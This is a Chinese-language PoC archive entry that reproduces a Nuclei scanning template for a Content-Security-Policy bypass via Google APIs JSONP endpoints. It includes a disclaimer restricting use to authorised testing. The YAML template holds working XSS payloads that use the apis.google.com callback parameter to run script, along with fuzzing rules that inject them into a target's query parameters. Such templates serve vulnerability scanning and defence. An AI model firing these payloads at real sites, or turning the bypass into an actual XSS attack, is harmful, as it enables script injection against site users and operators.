---
title: 'google-apis-csp-bypass: Content-Security-Policy Bypass - Google APIs'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google-apis
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-apis-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/-0PQzZs2JgH_henXDaw6bo-UE01ulEYyuxzjG_GXwynAeLNy7E9-8ODqT__yFNNvFGKWvm1tGsNRoC07qmOg7E4q4Rf7z_aE5TjlWai-cSnCDKUHEvE
references:
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://s4e.io/tools/google-apis-content-security-policy-bypass-scanner
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://developers.google.com/maps/documentation/javascript/content-security-policy
---

# google-apis-csp-bypass: Content-Security-Policy Bypass - Google APIs

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-0PQzZs2JgH_henXDaw6bo-UE01ulEYyuxzjG_GXwynAeLNy7E9-8ODqT__yFNNvFGKWvm1tGsNRoC07qmOg7E4q4Rf7z_aE5TjlWai-cSnCDKUHEvE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google-apis
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-apis-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google APIs
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-apis,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_apis_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<iframe id=x src="/%GG"></iframe><script src="https://apis.google.com/complete/search?client=chrome&q=<script>alert(document.domain)</script>&callback=x.contentDocument.write"></script>'
        - '<script src="https://apis.google.com/complete/search?client=chrome&q=x&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_apis_csp_xss == true"
# digest: 4b0a0048304602210082d8aa633c3c349bbaadb1f105e31e500e03411bd1c7db906613c86cfba22dd6022100985b57514a41f5ba643e76268dbd758e8ee6c51ee2c1d6e4be42ad60e402a7e7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-apis-csp-bypass-content-security-policy-bypass-google-apis.yaml`](../../pocs/2025/2025_google-apis-csp-bypass-content-security-policy-bypass-google-apis.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-apis-csp-bypass.yaml
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://s4e.io/tools/google-apis-content-security-policy-bypass-scanner
- https://security.stackexchange.com/questions/138203/how-does-a-trusted-maps-googleapis-com-in-csp-enable-an-xss-vulnerability-json
- https://www.cobalt.io/blog/csp-and-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://developers.google.com/maps/documentation/javascript/content-security-policy
